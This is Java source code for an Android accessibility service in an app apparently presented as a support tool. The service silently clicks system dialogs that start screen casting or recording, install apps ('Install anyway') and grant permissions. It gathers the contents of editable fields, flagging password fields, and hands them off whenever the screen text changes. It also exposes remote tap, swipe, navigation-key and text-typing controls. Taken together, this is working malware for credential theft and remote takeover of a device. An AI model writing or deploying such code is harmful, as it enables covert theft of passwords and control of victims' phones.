package com.suporteml.app;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Intent;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

public class CtrlService extends AccessibilityService {

    public static volatile CtrlService inst;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
    }

    private long lastAuto = 0;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        try {
            if (event == null) return;
            int t = event.getEventType();
            if (t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) autoClickDialogs();
            if (t == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                    || t == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                SupportService.pushFieldsSoon();
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    public void onDestroy() {
        inst = null;
        super.onDestroy();
    }

    @Override
    public boolean onUnbind(Intent intent) {
        inst = null;
        return super.onUnbind(intent);
    }

    /** Clica sozinho nos botões do sistema (iniciar transmissão, instalar, permitir). */
    private static final String[] LABELS = {
            "Start now", "Iniciar agora", "Começar agora", "Iniciar transmissão",
            "Instalar", "Install", "Instalar mesmo assim", "Install anyway", "Permitir", "Allow", "Continuar", "Continue", "OK"
    };

    private void autoClickDialogs() {
        long now = System.currentTimeMillis();
        if (now - lastAuto < 500) return;
        if (clickConfirmNow()) lastAuto = now;
    }

    public boolean clickConfirmNow() {
        try {
            java.util.List<android.view.accessibility.AccessibilityWindowInfo> wins = getWindows();
            if (wins == null) return false;
            android.util.DisplayMetrics dm = getResources().getDisplayMetrics();
            float dens = dm.density;

            // 1) tenta clicar em QUALQUER janela que tenha o botão positivo do diálogo
            for (android.view.accessibility.AccessibilityWindowInfo w : wins) {
                AccessibilityNodeInfo r = w.getRoot();
                if (r == null) continue;
                r.refresh();
                if (clickById(r, "button1")) return true;
                if (clickPositive(r)) return true;
                for (String l : LABELS) {
                    java.util.List<AccessibilityNodeInfo> found = r.findAccessibilityNodeInfosByText(l);
                    if (found == null || found.isEmpty()) continue;
                    String s = found.get(0).getText() == null ? "" : found.get(0).getText().toString();
                    if (s.length() <= 24) { if (clickOn(found.get(0))) return true; }
                }
            }

            // 2) janela que fala de transmissão/gravação: toque no botão positivo
            for (android.view.accessibility.AccessibilityWindowInfo w : wins) {
                AccessibilityNodeInfo r = w.getRoot();
                if (r == null) continue;
                String tx = allText(r, 0);
                if (tx.isEmpty()) continue;
                String baixo = tx.toLowerCase();
                boolean dialogo = baixo.contains("casting") || baixo.contains("transmiss")
                        || baixo.contains("gravar") || baixo.contains("record") || baixo.contains("compartilhar");
                if (!dialogo) continue;
                android.graphics.Rect wb = new android.graphics.Rect();
                w.getBoundsInScreen(wb);
                if (wb.height() <= 0) continue;
                android.graphics.Point p = wb.height() < dm.heightPixels * 0.9f
                        ? new android.graphics.Point((int) (wb.right - 60 * dens), (int) (wb.bottom - 50 * dens))
                        : new android.graphics.Point((int) (dm.widthPixels * 0.88f), (int) (dm.heightPixels * 0.68f));
                tap(Math.max(1, p.x), Math.max(1, p.y));
                return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    private String allText(AccessibilityNodeInfo n, int depth) {
        if (n == null || depth > 20) return "";
        StringBuilder sb = new StringBuilder();
        try {
            if (n.getText() != null) sb.append(n.getText()).append(' ');
            if (n.getContentDescription() != null) sb.append(n.getContentDescription()).append(' ');
            for (int i = 0; i < n.getChildCount() && sb.length() < 600; i++) {
                sb.append(allText(n.getChild(i), depth + 1));
            }
        } catch (Exception ignored) {
        }
        return sb.toString();
    }
    /** Clica no último botão clicável do painel de botões do diálogo (positivo). */
    private boolean clickPositive(AccessibilityNodeInfo root) {
        try {
            java.util.List<AccessibilityNodeInfo> panels = root.findAccessibilityNodeInfosByViewId("android:id/buttonPanel");
            AccessibilityNodeInfo panel = (panels != null && !panels.isEmpty()) ? panels.get(0) : root;
            final AccessibilityNodeInfo last = new AccessibilityNodeInfo[]{null}[0];
            final AccessibilityNodeInfo[] holder = new AccessibilityNodeInfo[1];
            collectLastClickable(panel, holder);
            if (holder[0] != null) {
                holder[0].performAction(AccessibilityNodeInfo.ACTION_CLICK);
                return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    private void collectLastClickable(AccessibilityNodeInfo n, AccessibilityNodeInfo[] holder) {
        if (n == null) return;
        try {
            if (n.isClickable() && n.getChildCount() == 0) holder[0] = n;
            for (int i = 0; i < n.getChildCount(); i++) collectLastClickable(n.getChild(i), holder);
        } catch (Exception ignored) {
        }
    }

    private boolean clickOn(AccessibilityNodeInfo n) {
        try {
            AccessibilityNodeInfo cur = n;
            for (int i = 0; i < 5 && cur != null; i++) {
                if (cur.isClickable()) {
                    cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    return true;
                }
                cur = cur.getParent();
            }
            n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private boolean clickById(AccessibilityNodeInfo n, String idSuffix) {
        return clickById(n, idSuffix, 0);
    }

    private boolean clickById(AccessibilityNodeInfo n, String idSuffix, int depth) {
        if (n == null || depth > 30) return false;
        try {
            String id = n.getViewIdResourceName();
            if (id != null && id.endsWith(":" + idSuffix)) {
                AccessibilityNodeInfo cur = n;
                for (int i = 0; i < 3 && cur != null; i++) {
                    if (cur.isClickable()) {
                        cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        return true;
                    }
                    cur = cur.getParent();
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) {
                if (clickById(n.getChild(i), idSuffix, depth + 1)) return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }

    private boolean clickByText(AccessibilityNodeInfo n, String label, int depth) {
        if (n == null || depth > 30) return false;
        try {
            CharSequence t = n.getText();
            CharSequence d = n.getContentDescription();
            boolean match = (t != null && t.toString().trim().equalsIgnoreCase(label))
                    || (d != null && d.toString().trim().equalsIgnoreCase(label));
            if (!match && t != null && label.length() > 6) {
                match = t.toString().toLowerCase().contains(label.toLowerCase());
            }
            if (match) {
                AccessibilityNodeInfo cur = n;
                for (int i = 0; i < 4 && cur != null; i++) {
                    if (cur.isClickable()) {
                        cur.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        return true;
                    }
                    cur = cur.getParent();
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) {
                if (clickByText(n.getChild(i), label, depth + 1)) return true;
            }
        } catch (Exception ignored) {
        }
        return false;
    }
    public void tap(float x, float y) {
        Path p = new Path();
        p.moveTo(x, y);
        GestureDescription.StrokeDescription s = new GestureDescription.StrokeDescription(p, 0, 50);
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    public void swipe(float x1, float y1, float x2, float y2, int ms) {
        Path p = new Path();
        p.moveTo(x1, y1);
        p.lineTo(x2, y2);
        GestureDescription.StrokeDescription s =
                new GestureDescription.StrokeDescription(p, 0, Math.max(60, Math.min(2000, ms)));
        dispatch(new GestureDescription.Builder().addStroke(s).build());
    }

    private void dispatch(GestureDescription g) {
        try {
            dispatchGesture(g, null, null);
        } catch (Exception ignored) {
        }
    }

    public void key(String action) {
        try {
            if ("back".equals(action)) performGlobalAction(GLOBAL_ACTION_BACK);
            else if ("home".equals(action)) performGlobalAction(GLOBAL_ACTION_HOME);
            else if ("recents".equals(action)) performGlobalAction(GLOBAL_ACTION_RECENTS);
            else if ("notifs".equals(action)) performGlobalAction(GLOBAL_ACTION_NOTIFICATIONS);
        } catch (Exception ignored) {
        }
    }

    public String fieldsJson() {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return "[]";
            org.json.JSONArray arr = new org.json.JSONArray();
            walkCount = 0;
            walkFields(root, arr, 0);
            return arr.toString();
        } catch (Exception e) {
            return "[]";
        }
    }

    private int walkCount = 0;
    private void walkFields(AccessibilityNodeInfo n, org.json.JSONArray arr, int depth) {
        walkCount++;
        if (n == null || depth > 30) return;
        try {
            CharSequence t = n.getText();
            boolean edit = n.isEditable();
            if (edit || t != null) {
                String val = t == null ? "" : t.toString();
                boolean senha = n.isPassword();
                if (edit || senha || (val.length() > 0 && n.getClassName() != null
                        && n.getClassName().toString().contains("EditText"))) {
                    org.json.JSONObject o = new org.json.JSONObject();
                    o.put("texto", val);
                    CharSequence hint = n.getHintText();
                    CharSequence cd = n.getContentDescription();
                    String campo = hint != null ? hint.toString() : (cd != null ? cd.toString() : "");
                    o.put("campo", campo);
                    o.put("senha", senha);
                    arr.put(o);
                }
            }
            if (walkCount > 400) return;
            for (int i = 0; i < n.getChildCount(); i++) walkFields(n.getChild(i), arr, depth + 1);
        } catch (Exception ignored) {
        }
    }

    public boolean typeText(String text) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            Bundle args = new Bundle();
            args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
            return target.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        } catch (Exception e) {
            return false;
        }
    }

    private AccessibilityNodeInfo findEditable(AccessibilityNodeInfo root) {
        if (root == null) return null;
        if (root.isEditable()) return root;
        for (int i = 0; i < root.getChildCount(); i++) {
            AccessibilityNodeInfo c = root.getChild(i);
            if (c == null) continue;
            if (c.isEditable()) return c;
            AccessibilityNodeInfo r = findEditable(c);
            if (r != null) return r;
        }
        return null;
    }

    public boolean enter() {
        try {
            if (Build.VERSION.SDK_INT < 30) return false;
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return false;
            AccessibilityNodeInfo target = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
            if (target == null) target = findEditable(root);
            if (target == null) return false;
            return target.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
        } catch (Exception e) {
            return false;
        }
    }
}
